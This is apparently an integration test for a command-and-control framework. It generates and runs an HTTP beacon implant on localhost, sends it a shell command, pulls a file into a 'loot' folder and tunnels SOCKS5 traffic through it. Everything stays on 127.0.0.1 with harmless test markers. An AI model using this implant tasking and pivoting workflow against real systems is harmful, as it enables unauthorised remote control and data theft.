"""HTTP beacon 模式 + SOCKS5 隧道 + 文件下载 联调。"""

import asyncio
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "helpers"))

# 同 test_e2e：用系统临时目录，别在仓库里建了再 rmtree。
TMP = tempfile.mkdtemp(prefix="yj_hs_")

from yitian.common.config import Config
from yitian.server.core import TeamServer
from mkpayload import make_payload
from yitian.server.listeners import HttpListener, TcpListener
from yitian.server.api import SocksServer

cfg = Config(os.path.join(TMP, "server.json"))
cfg.data.update({
    "db_path": os.path.join(TMP, "t.db"),
    "loot_dir": os.path.join(TMP, "loot"),
    "tcp_port": 18455,
    "http_port": 18081,
    "debug": True,
})
cfg.save()

srv = TeamServer(cfg)
http = HttpListener(srv, "127.0.0.1", cfg.http_port)
http.start()
time.sleep(0.5)
print("[*] HTTP listener up")

res = make_payload(srv, {"name": "hb", "host": "127.0.0.1", "port": cfg.http_port,
                         "transport": "http", "mode": "beacon",
                         "sleep": 1, "jitter": 0})
print("[*] payload:", res["path"])

errf = open(os.path.join(TMP, "agent.err"), "wb")
proc = subprocess.Popen([sys.executable, res["path"]],
                        stdout=errf, stderr=subprocess.STDOUT)

sess = None
for _ in range(80):
    time.sleep(0.25)
    alls = srv.registry.all()
    if alls:
        sess = alls[0]
        break

ok = True
if not sess:
    print("[!] HTTP beacon 未上线")
    proc.kill()
    print(open(os.path.join(TMP, "agent.err"), "rb").read().decode("utf-8", "replace")[:3000])
    sys.exit(1)

print("[+] HTTP beacon 上线:", sess.id, sess.transport)


def _txt(v):
    if v is None:
        return ""
    if isinstance(v, (bytes, bytearray)):
        return bytes(v).decode("utf-8", "replace")
    return str(v)


def wait_task(tid, timeout=40):
    t0 = time.time()
    while time.time() - t0 < timeout:
        t = srv.store.get_task(tid)
        if t and t["status"] == 2:
            return t
        time.sleep(0.25)
    return srv.store.get_task(tid)


# 1) shell over HTTP
tid = srv.task(sess.id, "shell", {"cmd": "echo HTTP_BEACON_OK"})
t = wait_task(tid)
out = _txt(t["output"])
print("[1] HTTP shell:", out.strip()[:120])
ok = ok and "HTTP_BEACON_OK" in out

# 2) 下载文件到 loot
src = os.path.join(TMP, "secret.txt")
open(src, "wb").write(b"downloaded-content-xyz")
tid = srv.task(sess.id, "download", {"path": src})
t = wait_task(tid)
out = _txt(t["output"])
print("[2] download:", out.strip().splitlines()[:1])
ok = ok and "downloaded-content-xyz" in out

# 3) SOCKS5 隧道：起一个本地回环 echo 服务，经植入体转发访问
echo_srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
echo_srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
echo_srv.bind(("127.0.0.1", 0))
echo_srv.listen(4)
echo_port = echo_srv.getsockname()[1]


def echo_loop():
    while True:
        try:
            c, _ = echo_srv.accept()
        except OSError:
            return
        threading.Thread(target=lambda s: (s.sendall(s.recv(1024)), s.close()),
                         args=(c,), daemon=True).start()


threading.Thread(target=echo_loop, daemon=True).start()

socks = SocksServer(srv, "127.0.0.1", 11080)
srv.cfg.data["_socks_target"] = sess.id
socks.start()
time.sleep(0.4)

try:
    s = socket.create_connection(("127.0.0.1", 11080), timeout=10)
    s.sendall(b"\x05\x01\x00")
    assert s.recv(2) == b"\x05\x00"
    s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton("127.0.0.1")
              + echo_port.to_bytes(2, "big"))
    rep = s.recv(10)
    s.sendall(b"PING_VIA_SOCKS")
    got = s.recv(64)
    print("[3] SOCKS 回显:", got)
    ok = ok and got == b"PING_VIA_SOCKS"
    s.close()
except Exception as exc:
    print("[3] SOCKS 失败:", exc)
    ok = False
socks.stop()
echo_srv.close()

proc.kill()
proc.wait()
errf.close()
err = open(os.path.join(TMP, "agent.err"), "rb").read().decode("utf-8", "replace")
if err.strip():
    print("---- agent stderr ----")
    print(err[:2000])

print("\nRESULT:", "ALL PASS" if ok else "FAILURES")
sys.exit(0 if ok else 1)
